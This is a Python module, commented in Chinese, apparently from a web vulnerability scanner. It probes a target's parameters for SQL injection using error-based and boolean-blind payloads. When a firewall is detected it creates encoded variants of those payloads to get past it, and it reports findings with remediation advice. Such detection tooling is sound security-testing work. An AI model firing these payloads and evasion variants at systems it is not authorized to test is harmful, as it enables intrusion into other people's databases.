"""SQL注入检测POC"""

import re
from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH


class SQLiPOC(BasePOC):
    tags = ["injection", "sqli"]
    name = "SQL注入"
    severity = SEVERITY_HIGH
    category = "注入漏洞"

    # 传统回退模式使用的默认参数名
    DEFAULT_PARAMS = [
        "id", "page", "cat", "user", "item", "product", "article", "news",
    ]

    PAYLOADS = [
        "' AND '1'='1",
        "' AND '1'='2",
        "' OR '1'='1",
        "1' AND 1=1--",
        "1' AND 1=2--",
        "1 AND 1=1",
        "1 AND 1=2",
        "' UNION SELECT NULL--",
    ]

    SQL_ERRORS = [
        "sql syntax", "mysql_fetch", "odbc", "ORA-", "SQL Server",
        "PostgreSQL", "SQLite", "syntax error", "unexpected",
    ]

    async def check(self) -> Optional[bool]:
        points = await self.discover_insertion_points()
        if points:
            return await self._check_with_points(points)
        return await self._check_legacy()

    # ------------------------------------------------------------------ #
    # 插入点驱动检测
    # ------------------------------------------------------------------ #

    async def _check_with_points(self, points) -> Optional[bool]:
        # WAF 检测 → 生成 Ghost Bits 编码变体
        _ghost_payloads = []
        if self.http.waf_detected:
            for p in self.PAYLOADS:
                try:
                    _ghost_payloads.extend(self.encode_payload(p))
                except Exception:
                    pass
        all_payloads = self.PAYLOADS + [gp for gp in _ghost_payloads if gp not in self.PAYLOADS]

        for point in points:
            # SQLi 主要关注参数和body，跳过path/fragment/header/cookie
            if point.location in ("path", "fragment", "header", "cookie"):
                continue

            base_url, base_kwargs = point.inject("1")
            base_resp = await self.http.request(
                point.method, base_url, use_cache=False, **base_kwargs,
            )
            if not base_resp or base_resp["status"] != 200:
                continue
            base_text = base_resp["text"]

            for payload in all_payloads:
                new_url, kwargs = point.inject(payload)
                test_resp = await self.http.request(
                    point.method, new_url, use_cache=False, **kwargs,
                )
                if not test_resp or test_resp["status"] != 200:
                    continue

                # 错误注入检测
                test_text = test_resp["text"].lower()
                if any(e.lower() in test_text for e in self.SQL_ERRORS):
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=new_url,
                        detail=f"参数 {point.name} ({point.location}) 可能存在SQL注入",
                        evidence=f"Payload: {payload}\n响应包含数据库错误信息",
                        solution="使用参数化查询/预编译语句，对用户输入进行严格过滤和转义",
                        request_raw=test_resp.get("request_raw", ""),
                        response_raw=test_resp.get("response_raw", ""),
                    ))
                    return True

                # 布尔盲注检测
                if "AND 1=1" in payload or "AND '1'='1" in payload:
                    diff = abs(len(base_text) - len(test_resp["text"]))
                    if diff < 20:
                        new_payload = (
                            payload.replace("1=1", "1=2")
                            .replace("'1'='1", "'1'='2")
                        )
                        test2_url, test2_kwargs = point.inject(new_payload)
                        test2_resp = await self.http.request(
                            point.method, test2_url,
                            use_cache=False, **test2_kwargs,
                        )
                        if (
                            test2_resp
                            and abs(len(test2_resp["text"]) - len(test_resp["text"])) > 50
                        ):
                            delta = abs(
                                len(test2_resp["text"]) - len(test_resp["text"])
                            )
                            self.logger.add_result(ScanResult(
                                module="漏洞扫描",
                                name=f"{self.name}(布尔盲注)",
                                severity=self.severity,
                                target=base_url,
                                detail=f"参数 {point.name} ({point.location}) 可能存在布尔盲注",
                                evidence=(
                                    f"真条件与基线响应几乎相同，但伪条件导致"
                                    f"响应长度显著变化（差{delta}字节）"
                                ),
                                solution="使用参数化查询，部署WAF",
                                request_raw=test2_resp.get("request_raw", ""),
                                response_raw=test2_resp.get("response_raw", ""),
                            ))
                            return True
        return None

    # ------------------------------------------------------------------ #
    # 传统硬编码参数检测（回退兼容）
    # ------------------------------------------------------------------ #

    async def _check_legacy(self) -> Optional[bool]:
        # WAF 检测 → 生成 Ghost Bits 编码变体
        _ghost_payloads = []
        if self.http.waf_detected:
            for p in self.PAYLOADS:
                try:
                    _ghost_payloads.extend(self.encode_payload(p))
                except Exception:
                    pass
        all_payloads = self.PAYLOADS + [gp for gp in _ghost_payloads if gp not in self.PAYLOADS]

        for param in self.get_params(self.DEFAULT_PARAMS):
            url = f"{self.target.url}?{param}=1"
            base_resp = await self.http.get(url)
            if not base_resp or base_resp["status"] != 200:
                continue
            base_text = base_resp["text"]

            for payload in all_payloads:
                test_url = f"{self.target.url}?{param}={payload}"
                test_resp = await self.http.get(test_url)
                if not test_resp or test_resp["status"] != 200:
                    continue

                diff = abs(len(base_text) - len(test_resp["text"]))
                test_text = test_resp["text"].lower()
                if any(e.lower() in test_text for e in self.SQL_ERRORS):
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=test_url,
                        detail=f"参数 {param} 可能存在SQL注入",
                        evidence=f"Payload: {payload}\n响应包含数据库错误信息",
                        solution="使用参数化查询/预编译语句，对用户输入进行严格过滤和转义",
                        request_raw=test_resp.get("request_raw", ""),
                        response_raw=test_resp.get("response_raw", ""),
                    ))
                    return True

                if "AND 1=1" in payload or "AND '1'='1" in payload:
                    if diff < 20:
                        new_payload = (
                            payload.replace("1=1", "1=2")
                            .replace("'1'='1", "'1'='2")
                        )
                        test2_url = f"{self.target.url}?{param}={new_payload}"
                        test2_resp = await self.http.get(test2_url)
                        if (
                            test2_resp
                            and abs(len(test2_resp["text"]) - len(test_resp["text"])) > 50
                        ):
                            delta = abs(
                                len(test2_resp["text"]) - len(test_resp["text"])
                            )
                            self.logger.add_result(ScanResult(
                                module="漏洞扫描",
                                name=f"{self.name}(布尔盲注)",
                                severity=self.severity,
                                target=url,
                                detail=f"参数 {param} 可能存在布尔盲注",
                                evidence=(
                                    f"真条件与基线响应几乎相同，但伪条件导致"
                                    f"响应长度显著变化（差{delta}字节）"
                                ),
                                solution="使用参数化查询，部署WAF",
                                request_raw=test2_resp.get("request_raw", ""),
                                response_raw=test2_resp.get("response_raw", ""),
                            ))
                            return True
        return None
